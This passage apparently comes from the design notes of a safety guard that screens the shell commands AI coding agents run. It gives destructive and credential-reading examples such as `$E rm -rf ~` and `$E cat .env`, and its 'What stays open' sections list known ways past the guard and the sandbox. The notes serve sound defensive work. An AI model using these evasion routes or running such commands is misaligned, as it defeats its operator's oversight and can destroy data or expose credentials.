  said so). In an interpreter's code, the program's own environment reaches
  what the code runs (`JHON_SETTINGS=$TMPDIR/s.toml python3 up.py` passes),
  a backtick span inside a quoted string is markup, never a command, a
  backtick alone no longer marks python, JavaScript or PHP code as code that
  runs programs, and a string a print, a write, a log call or a replace is
  given, or a docstring, is text; the refusal of code that runs jhon names
  the scratch form for the program. `go run …/cmd/jhon` is read for the
  settings and the install, and, since T302, for `start --approve-hooks` and
  sync (next bullet); every other jhon rule reads jhon by its name, as on
  main.
- **Jhon's own command through `go run` (T302, the owner's decision,
  phase2-guards L162; its confirmation round, L170).** The guard reads the
  words as cmd/go does: go's own `-C <dir>` before `run` (`-C=`, `--C`, as
  cmd/go's handleChdirFlag takes it), then `go run`'s flags (each value flag
  takes the next word unless written with `=`; the value and boolean tables
  are held by a test to the installed toolchain's own sources, so a flag a
  later go adds fails that test), `-C <dir>` followed, `--` ending them, then
  the package: a path (`./engine/cmd/jhon`, with a trailing slash, an
  absolute or `../` path, `.` or the .go files inside engine/cmd/jhon, after
  a cd, `env -C` or a wrapper the guard unwraps such as timeout or nice) or
  the module path `github.com/jachavarro2004/jhon-agent/engine/cmd/jhon`
  (`@version` too). A folder is Jhon's command when the nearest go.mod at or
  above it names Jhon's module and the folder is its engine/cmd/jhon; where
  no go.mod can be read (the folder unresolved, none above it, a FIFO or a
  device, which the guard opens without waiting and does not read), a folder
  that ends in cmd/jhon counts; one whose go.mod names another module never
  does. Where the guard cannot place the package (a flag go does not take, a
  word the shell rewrites, a `...` pattern), it fails closed: if a word could
  be Jhon's command (one ending in cmd/jhon, or a pattern that may match it:
  `./...`, `./engine/...`, `./engine/cmd/...` and the module path with `/...`
  each run jhon in Jhon's module, checked with go 1.27.4, as go run takes the
  one main package a pattern matches), `start --approve-hooks` among the
  words is asked. Such a `… start --approve-hooks` gets the ask `jhon start
  --approve-hooks` gets, word for word, for every caller and mode. Such a
  `… sync` keeps its verdict in every mode for every caller (no ask: every
  go-run sync of the owner's in the 30 days measured is his release flow,
  `… test && … sync && … publish`, 351 lines, 340 of them a sub-agent's,
  which the by-name ask would stop at sync) and runs with one note: `go run
  …/cmd/jhon sync: it builds and installs Jhon from <tree>; a program go run
  builds does not run from the checkout, so sync takes JHON_ROOT, then
  JHON_SOURCE, then the checkout it last installed from; `jhon sync` by name
  is the owner's: asked at the top level, refused to a sub-agent`. The tree is
  release.Locate's for that program: JHON_ROOT when it is a checkout, else
  JHON_SOURCE, else the install record's checkout, else ~/dev/jhon, a
  relative one resolved in the folder go runs jhon in (`-C`'s), each through
  links (one the guard cannot resolve is said so); the folder the line runs
  in never counts by itself, so a release flow run in a worktree installs the
  recorded checkout's HEAD, and the note says so. The install record is read
  where jhon reads it, for the HOME and XDG_STATE_HOME the line gives jhon
  (the hook's when the line sets none), and as jhon reads it (a record needs
  installed_at and commit); a value the guard cannot read makes the tree "a
  tree the guard cannot read (…)", and the read never blocks: a FIFO, a
  folder or a file over 1 MiB there is no record, for `jhon sync` by name as
  well. A pattern's sync gets no note. It reaches the agent as every guard
  note does: `additionalContext` beside the allowed call (Claude Code keeps
  the hook's output in the transcript as the call's `hook_success`
  attachment; pi adds it to the call's result). Telemetry records the call's
  decision as `context`, without the text; `jhon audit` counts it as a note
  of safety-guard, class advisory (T275). A line refused or asked for
  something else shows no note.
- **Submodules (U3 fix B4).** A submodule is a git of its own, whose filter
  drivers the neutral reads never empty. pi's status and diff and Jhon's own
  Go reads (`project.ReadGitCmd`) run with `--ignore-submodules=dirty`,
  `diff.ignoreSubmodules=dirty`, `submodule.recurse=false` and
  `status.submoduleSummary=false`, so neither looks into a submodule's work
  tree. Side effect: a submodule dirty only in its work tree (an edit inside
  it, not committed there) is not listed in pi's changes view nor counted by
  Jhon's clean-tree checks; a submodule whose commit moved still is. Checked:
  rev-parse, worktree list and `git config` never enter a submodule; every
  child git a status starts inherits the neutral keys through the
  environment.
- **A volume bound to a host folder (U5 fix B5).** `--mount
  type=volume,…,volume-opt=device=<path>` and `docker|podman|nerdctl volume
  create --opt device=<path>` (`-o`, glued or after `=`) are the mount of
  that folder: Jhon's and the runtimes' folders refused, the home or `/`
  read-write an outside write, `o=…,ro` read-only.
- **Smaller fixes (L124 advisories).** format-edit keeps only the last 4 KiB
  of a formatter's error output (A1). `jhon profile set` refuses a model value
  with a newline or another control character, and the render writes a model
  or effort value YAML would not read as plain text quoted, so a profiles
  file edited by hand cannot end an agent's frontmatter or strip its guard
  hooks (A3: the worry held end to end before the fix: such a value removed
  jhon-builder's hooks). The file JHON_PROFILES names (`jhon profile`, `jhon
  start`, `jhon settings`) and the folder JHON_GO_CACHE names (`jhon sync`,
  `release`, `test`, `update`) are judged as writes there (A4). A removal of a
  runtime's projection is refused naming the projection (A5).

### What stays open (T293)

These are accepted, by the owner's decisions or as the limits of reading a
line:

- jhon renamed, copied, linked or built under another name (`go build -o`),
  `go run .` from inside engine/cmd/jhon, and a jhon reached through a
  variable: the settings and install rules read jhon by its name, a path to
  it, a shell's `jhon …` and `go run …/cmd/jhon`.
- An interpreter that writes Jhon's files itself, sets its own environment
  (`subprocess.run(…, env={…})`), or hands a shell a backtick span
  (`os.system("…`jhon update`…")`): the code reader reads strings, not what
  the code computes.
- `go run …/cmd/jhon sync` is noted, not asked (T302; the owner's decision,
  phase2-guards L162: every go-run sync of his measured is the release flow,
  351 lines, 340 of them a sub-agent's, which the by-name ask would refuse at
  sync). So in a Jhon checkout an agent can install the tree with no ask by
  writing sync through go run; the note names the tree it installs. `…
  start --approve-hooks` is asked as by its name. The settings and install
  rules still read only a go-run word ending in cmd/jhon, not go's own `-C`
  before run, `go run .`, run's `-C` or the .go files of engine/cmd/jhon, and a module whose
  go.mod a line writes before it runs (a clone, a worktree it adds) is read
  by its folder.
- Ways to run Jhon's command through go that the guard does not read as
  such, by name or through go run, as on main (T302's round, L170, A2): a
  shell glob in the package word (`go run ./engine/*/jhon …`), a link inside
  the module that names engine/cmd/jhon, a shell function or `bash -c '… "$@"'`
  handing jhon its words, words the shell computes (`go run ./engine/cmd/jhon
  start $(echo --approve-hooks)`), a versioned go binary (`go1.27.4 run …`),
  a package of the project's own that runs jhon, and `go build -o x
  ./engine/cmd/jhon && ./x start --approve-hooks`. By name, `jhon start
  $(echo --approve-hooks)`, whose flag an expansion builds, is allowed, as on
  main (A3). A line holding a lone `.` word (`go -C engine/cmd/jhon run .
  sync`) reads as one that may source a file and set any variable, so the
  sync note says the tree is one the guard cannot read. GOFLAGS' `-modfile`,
  a go.work or a replace that points Jhon's module elsewhere are not read.
- Container setups the line does not show: compose files, `--volumes-from`,
  `--privileged`, a docker socket mounted into a container.
- gemini, opencode and aider as deploy tools (not refused).
- A submodule's own dirt in its work tree is not shown (B4's side effect).
- A scratch exemption fails closed: a line that drops and sets the variable
  again in a way the guard cannot follow is refused, even when it would have
  reached scratch (`env -i … JHON_SETTINGS=<scratch> jhon …`).
- A home that lies inside a scratch root (`$TMPDIR`, `/tmp`: a test's or a
  scratch install's) is a scratch home: removing its protected paths
  (`~/.config/jhon`, a runtime's projection) passes, as on main, because the
  deletion rule's scratch roots come first, while a write there stays
  refused. The owner's real home never lies in a scratch root.

## A command word the guard cannot read (T228)

The reader takes a program's first word as written, so a word the shell
computes named a program of its own that no rule knew, and the line behind
it was judged nowhere: `$E rm -rf ~` (`E` unset, or set empty) reached
only the class rule's question, which super-yolo passes with a note, and
`$E cat .env` and `$E touch <grants>/x` passed in every mode; so did
`$(echo rm) -rf ~`, `${X:-rm} -rf ~`, `${E}rm -rf ~`, `/usr/bin/r[m] -rf
~`, `X='aws cloudformation delete-stack …'; $X`, `"$@" <line>`, an array
(`a=(<line>); "${a[@]}"`), and each behind `command`, `env`, `exec`,
`nice`, `xargs`, `noglob`, zsh's `-` and `repeat`, `sh -c '…'` and `jhon
sandbox run … --`. Now, for every caller, in every mode, a command word
the guard cannot read, or the program a wrapper it unwraps runs (env,
command, exec, nice, nohup, timeout, setsid, stdbuf, time, xargs, find
-exec, builtin, zsh's precommands, repeat), is judged in these
readings, each beside the others:

- **The line's own value.** A value the line gives the command word is
  read as the shell runs it: an empty one is dropped (the next word is the
  program), one with blanks, or with a character the line sets `IFS` to,
  is split as bash splits it (zsh does not, so for zsh this is the strict
  side), an array's elements stand in its place (`$a`, `${a[@]}`,
  `${a[*]}`; `${a[N]}` as bash's and as zsh's element), `X+=` and
  `a+=(…)` append, and an operator on a name the line sets is applied
  (`${X#…}`, `${X%…}`, `${X/…/…}`, `${X:n}`, `${X,,}`, `${X^^}`). Behind a
  wrapper the same value is split too (`X='<line>'; env $X`). The value read
  replaces the word: a line such as `E="env -i PATH=…"; $E git push` is
  judged as the push it is, not as the class rule's question about a
  program it cannot see.
- **The texts the line hands the word.** The ways a line can hand a value
  to a word the shell computes are an open list, so the guard does not
  follow them one by one: when such a word stays unread, every literal text
  the line binds to a name or to the positional parameters may be its
  value, and is judged as what may run: as a line of its own, as its words,
  and in the word's place before the command's other words. Those texts
  are: an assignment's value (a prefix assignment's, as in `X='<line>' bash
  -c '$X'`, and `env NAME=value`'s included), the operands of `set`, a
  `for` list, a here-string (`read X <<< '…'`, `while read …; done <<<
  …`), the arguments of `printf -v`, a parameter's default, assignment or
  alternative word (`${X:=…}`), the arguments of echo and printf inside a
  substitution (nested, or after `;`), and the arguments of a call to a
  function the line defines whose body runs a positional parameter as its
  command word (`f() { "$@"; }; f <line>`). A text that judges allow adds
  nothing; a refusal or a question is the line's, named `(written on the
  line, and the command word `$X` may run it)`. A quoted string the line
  hands no name keeps main's verdict: a remote command given to an ssh
  helper, a commit message, a hook's payload, or `echo '<line>' | $SH`,
  whose input the class rule asks about as before.
- **The strict side.** A command word that stays unread may become
  nothing, `--` or a wrapper, so the words after it are judged as the
  program they may be, from the places T292's strict reading names: after
  the word, after each later `--` and after each later word the shell
  rewrites.
- **Its own shapes.** Where the line or the disk tells what the shell
  makes of the word, it is read so too: a substitution whose output the
  reader knows (`$(echo rm)`, backquotes, quoted or not, after another
  unread word too); an operator on a name the line does not set, where a
  default or an assignment gives its word, an alternative (`${X+w}`,
  `${X:+w}`) gives both nothing and its word, as the environment may set
  the name or not, and a stop (`${X?}`) gives no reading (the shell stops,
  or runs the environment's value); a variable the line does not set glued
  to a name (`${E}rm`, read empty) and a positional parameter a shell's
  string is given; zsh's `=name`, a glob qualifier at the word's end
  (`rm(N)`) and an extended glob's alternatives (`@(rm)`); a brace list's
  alternatives with an empty one dropped (`{git,} push` is `git push`,
  bash's reading; zsh refuses the line) and a brace sequence (`{r..r}m`:
  letters, or integers at most 64 apart); and a glob's matches. A glob is
  read on disk only where its folder part holds no glob character, by one
  listing of at most 4,096 entries of a path that is a folder (no entry is
  opened, nothing is recursive), keeping at most 16 matches, while the line
  has spent less than 100 ms listing folders; every match is a word, the
  first the program, and each match is the program too. A glob with no
  folder part is the line's folder's (its `cd` followed), its matches bare
  names as the shell runs them, and a name the line writes elsewhere that
  it matches is one (`touch rm && r[m] …`). Past any of these bounds the
  glob gets the strict side only. A glob inside a text the line hands the
  word is not read on disk.
- **A shell's string.** Such a word given `-c <string>` may be a shell:
  the string is judged as a line, its refusals and its questions kept, the
  class rule's own aside (`$SH -c 'rm -rf ~'` is refused).
- **Credentials.** A credentials file among the words of such a word is
  refused as content, as a listed reader's operand is (the word may be
  `cat`): by its name where it is not there, beside T287's refusal of one
  that is. A template, an option's value and a glob the line quotes are not.
- **zsh's spellings the parser refuses** (`${=X}`, `${(z)X}`, `$=X`,
  `rm(N)`, and a bracket glob that opens a command, `r[m] …`) are read as
  bash reads the same command too, beside the question about a line the
  guard cannot read.

The refusal names the hidden command, the word that hid it and the fix:
`refused: rm -r ~ (behind the command word `$E`, which the shell computes,
so the guard judges the words after it as the program they may be): it
reaches the home directory. This is destructive or irreversible, and never
granted to an agent. Write the command itself, with no computed word in
front of it.` A question names the same (`push: git push (behind the
command word `$E`, which the shell computes)`); a value read is named as
`(the value the line gave `$X`)` and a shape as `(read from `${X:-git}`)`.
The credentials reason of `$E cat .env` is said once. A harmless line
behind any of these words stays allowed, and so do a variable the line sets
to a one-word program (`X=rm; $X`), zsh's precommands and qualifiers,
path-shaped words (`$HOME/bin/x`, `"$dir"/script.sh`, `./$x`, read by their
last part as before), eval, and a verifier's `$J version` or `"$J" hook …`
with `J` set on an earlier line (test/guards/owner_command_shapes_test.go
pins 45 such shapes allowed with no output).

Bounds, per line: the texts the line hands the word are at most 64, with
at most 2,048 words in them, and at most 512 readings of them are judged;
the strict readings judge at most 4,096 word lists. A line past a bound
that has a command word the guard cannot read is refused, with the same
fix; a line with no such word never enters these readings.

Measured on the owner's agent shell lines since 2026-11-01 (154,429),
each judged in process by main (08c4a18) and by the change: 133 change
verdict, 50 in Jhon's own repository, 80 in verifier probes and 3
elsewhere, those 3 asks of a remote program (ssh) found behind a `$VAR`
that a substitution sets (asked at the top and refused to a sub-agent in
normal mode, passed in yolo and super-yolo), none a refusal. 5 lines of
Jhon's own verifiers drop the class rule's question, as the line's value
(`E="env -i …"; $E …`) is now read and judged as the line it is.
Judging every quoted string, as the adversarial round first proposed,
refused 3 lines outside Jhon's repository (an ssh helper given a remote
command that holds sudo); the owner chose the texts the line hands the word
(phase2-guards L135), and test/guards/ssh_helper_arguments_test.go keeps that
shape's verdict. Cost, `jhon hook safety-guard`, median of 20 runs, main
against the change: an ordinary 2k line 62.0 and 63.4 ms; 42 commands
behind unread words 67.1 and 84.9 ms; 500 such commands joined by `;`
75.1 and 85.2 ms; an 87 KB line behind `$E` 777 and 780 ms (5 runs);
`/*/*/*/*/x[y] a` 37.3 and 41.5 ms.

What stays open, by the owner's decision (phase2-guards L111, option A): a
command word whose value is not written on the line: a file (`$(cat f) -rf
~`), a program's output the reader does not know (`X=$(command -v rm); $X
-rf ~`), the environment, or arguments from outside (a function's `"$@"`
reached from outside the line). The class rule asks when the words after it
hold a command it names (rm and its kin, git, gh, jhon, a shell, a
wrapper), and super-yolo passes that question with a note, as before.

What contains them is the sandbox, when it is on: every form above runs
with `--profile work` (`jhon sandbox profile` answers `work` for any line
that is not literal, even with `sandbox.deploy_tools` set), so the hidden
command runs inside. There a write outside the working set, into Jhon's
grants and into the home fails (`Read-only file system`), gh's tokens and
the clouds' credential variables are unset and the home's credentials
folders hidden; the network is open. Three cases it does not contain: a
read of a credentials file inside the working set (a project's `.env`,
which nothing in the sandbox masks: the guard's refusal above is what
stops the visible ones), the removal of the working set (the project, its
worktrees, the workspace members and the `sandbox.allow_write` folders are
writable), and an outward line whose credential is in reach inside (a
token in a repository's `.git/config` remote URL, or a token file in the
working set). With the sandbox off nothing contains them.

## Read-only by construction: inspect-guard (T271)

An inspecting agent (the Prism facets, pi's `inspect` tool) runs any line
whose every construct and every program is on a closed read-only list, and
keeps that program's rule: pipes, `&&`, `;`, quoting, subshells, `for`
loops, `$(…)` and `<(…)` of read-only programs all pass. Anything not on
the list is refused with the program named and a fix (the Read, Grep or
Glob tool, or hand the line to the agent that launched you).

- Programs with no option that writes or runs: `cat tac head tail wc grep
  egrep fgrep ls stat du df cut tr paste column nl fold rev comm join cmp
  diff od hexdump strings *sum cksum basename dirname realpath readlink pwd
  echo true false test [ seq sleep id whoami uname nproc which type jq`,
  and `cd pushd popd shift exit break continue :`.
- With a rule: `rg` (no `--pre`, `--hostname-bin`), `fd` (no `-x`, `-X`),
  `find` (no `-delete`, `-fprint*`, `-fls`; `-exec`, `-execdir`, `-ok`,
  `-okdir` only of a program above), `xargs` (operands it does not show only
  to a program above; without `-0` or `-d` xargs removes quotes and
  backslashes from its input, so an input that holds a quote or a
  backslash is one it does not show, and an `-I` line loses its leading
  blanks as xargs strips them: L166), `sort` (no `-o`, `-T`,
  `--compress-program`), `uniq`
  and `xxd` (one operand, no `-r`), `tree` (no `-o`, `-R`), `file` (no
  `-C`), `tee` (no file), `base64` (no `-o`), `date` (a `+format` only),
  `printf -v` and `read` (the names below), `set` (`-e -u -x -v -f`, `-o
  pipefail`).
- `sed` to page through text (T300): `git show <commit>:<path> | sed -n
  '100,400p'`, `… | cat -n | sed -n '60,140p;300,320p'`, `sed
  's#^[^:]*:##'`. Its script holds only `p`, `d`, `=`, `q`, `Q` and `s`
  without the `w` or `e` flag, each with line, `$`, `first~step`, `+N`,
  `~N` or regex addresses and `!`, separated by `;` or newlines, in `-e`,
  `--expression` or the first operand; options only `-n -e -E -r -s -u -z
  -l` and `--quiet`, `--silent`, `--expression`, `--regexp-extended`,
  `--separate`, `--unbuffered`, `--null-data`, `--zero-terminated`,
  `--line-length`, `--posix`, `--debug`, `--sandbox`, `--help`, `--version`
  (or the one option a prefix names), and a script is needed: `sed --help`
  or `sed --version` alone is refused. Every option comes before the first
  operand, and `-l` (`--line-length`) takes a number: with POSIXLY_CORRECT
  set, or a BSD sed, options end at the first operand, which is then the
  script (`sed 'w x' -e p` writes x), so a later option is refused with the
  line written options first (L166). Never `-i` or `--in-place`, `-f`, a
  `w`, `W`, `r`, `R` or `e`
  command, a block, a comment, nor a sed word the shell builds or expands
  (a variable, a substitution, `$'…'`, a glob, a brace). Where the guard
  and GNU sed could disagree on where a regex, a replacement or an address
  ends, which is what turns a tail into a `w` flag, the script is refused:
  a `\c`, `\d`, `\o` or `\x` escape (GNU sed reads `\c` with the
  character after it, a backslash included, so `s#\c\#a#w f#` writes `f#`,
  and sed opens a `w` file while it parses, before a later error: L154), a
  bracket expression that holds the delimiter or a backslash, a delimiter
  other than one of `/#|:,@%!_=+~.;-` (`^` is out: an older sed may not
  read brackets as GNU sed 4.10 does), a byte past ASCII, and a piece that
  ends in a backslash (sed joins it with the next `-e`). A test runs every
  line the guard passes of 41,455 generated ones (2,441 pass, 900 of them
  fed through the real xargs) with the real GNU sed, without and with
  POSIXLY_CORRECT, in a folder of victim files, and fails on any file
  created or changed there or one folder up, whether or not sed compiles
  it; GNU sed's own `--sandbox` (which refuses e, r and w) is a second
  signal.
- `awk` for inspection (T329): `awk [-F ,|-F :] 'program' [file ...]`
  by its bare name, not through `xargs`, `find -exec` or another launcher.
  The single-quoted program is exactly one of these forms, with optional
  spaces or tabs at token boundaries:
  - `{print}` or `{print $1, $2}`: `print` alone or with a comma-separated
    list of literal field references (`$` followed by 1–3 ASCII digits).
    One trailing semicolon inside the braces is optional.
  - `NR>=100 && NR<=400`: one or two comparisons of `NR` to a 1–9 digit
    ASCII decimal using `==`, `<`, `<=`, `>` or `>=`, joined only by `&&`.
    The implicit action prints the matching record to stdout.

  Without files it reads stdin. Files are literal relative paths with an
  optional leading `./`; components use ASCII letters, digits, `.`, `_`,
  or `-`, excluding `.` and `..`. An option-looking operand, any other
  option, awk assignment, shell expansion, or other program is refused.
  Neither grammar executes another command, opens a program-supplied
  file, or writes outside stdout. Every input file still goes through the
  existing credential check, including symlink targets. This is not a
  general awk parser. `gawk`, `mawk`, `nawk` and the pagers (`less`, `more`,
  `most`) stay refused. For an unsupported awk, sed or pager form, page with
  `sed -n '<from>,<to>p'`, head or tail, and filter with grep, cut or sort.
- `git`: `-C`, `--git-dir`, `--work-tree`, `--no-pager` and the pathspec
  globals; the reading subcommands (log, show, diff, grep, blame, ls-files,
  ls-tree, cat-file, rev-parse, rev-list, describe, merge-base, status, …);
  branch and tag only listing, remote only bare, `-v` and `get-url`, config
  only get and list, stash, worktree, reflog and notes only list or show.
  Never `-c`, `--config-env`, `--exec-path`, `--output`, `--ext-diff`,
  `--textconv`, `--filters` or `git grep -O`, nor any abbreviation of
  them; `--text` (`-a`) is an option of its own, not an abbreviation of
  `--textconv` (T300). fetch, push and ls-remote reach the network.
- Redirections: `<`, here-docs and here-strings, `N>&M`, and `>` only to
  `/dev/null`, `/dev/stdout` or `/dev/stderr`.
- An assigned name (`x=v`, `read`, `for`, `printf -v`) is lowercase and
  absent from the environment, so no assignment changes what a program
  reads or which program runs. `export`, functions, aliases, `source`,
  `eval`, `[[ ]]`, arithmetic, background jobs and every wrapper (`timeout`,
  `env`, `command`, `time`) are not on the list.
- A word whose first character the shell decides (a leading glob, a
  variable, a substitution) before `--`, given to a program with an option
  that writes or runs, is refused: a file named `--pre=sh` would become one.
  The fix is to write it after `--`; for git, where a word after `--` is a
  path, a revision or a `<revision>:<path>` is written as the commit's hash
  itself (`git show <hash>:<path>`, `git diff <hash> <hash>`): `git show --
  "<rev>:<path>"` prints nothing (T300, L154).
- Jhon's own readers in `inspect_allow` (`codegraph callers`, `jhon review
  freeze`, …) run besides, each as one program of the line. A read reaches
  any folder, as the Read tool's does; credential contents stay refused as
  above.

pi's `inspect` tool runs the very string the guard judged through `bash
--noprofile --norc -c`, with `BASH_ENV` and `ENV` unset. This too is a
filter, not a container: the sandbox contains.

`jhon audit` reads the refusal a session recorded, not today's guard: a
session from before T300 in which a reviewer's `… | sed -n '<from>,<to>p'` was
refused and retried with head or tail keeps showing that retry as a
refusal-bypass suspect. Sessions after it do not, because the line is no
longer refused.
